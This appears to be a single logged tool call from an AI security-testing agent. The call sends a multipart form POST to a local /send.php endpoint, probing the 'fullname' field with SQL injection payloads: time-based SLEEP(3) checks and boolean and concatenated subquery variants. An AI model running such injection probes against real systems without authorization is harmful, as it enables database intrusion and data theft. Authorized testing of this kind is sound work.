# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"multipart/form-data 下含 filename 与文件字段的注入变体测试","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"max-body-size":0,"max-requests":8,"packet":"POST /send.php HTTP/1.1\r\nHost: 127.0.0.1:33084\r\nContent-Type: multipart/form-data; boundary=----X1\r\nConnection: close\r\n\r\n------X1\r\nContent-Disposition: form-data; name=\"fullname\"\r\n\r\n{{params(p)}}\r\n------X1\r\nContent-Disposition: form-data; name=\"email\"\r\n\r\ne@t.com\r\n------X1\r\nContent-Disposition: form-data; name=\"phone\"\r\n\r\n1\r\n------X1\r\nContent-Disposition: form-data; name=\"subject\"\r\n\r\ns\r\n------X1--\r\n","redirect-times":0,"timeout":15,"variables":{"p":["a","a' AND SLEEP(3)#","a' AND '1'='2","a'||(SELECT SLEEP(3))||'"]}},"identifier":"multipart_file_field_probe"}
```

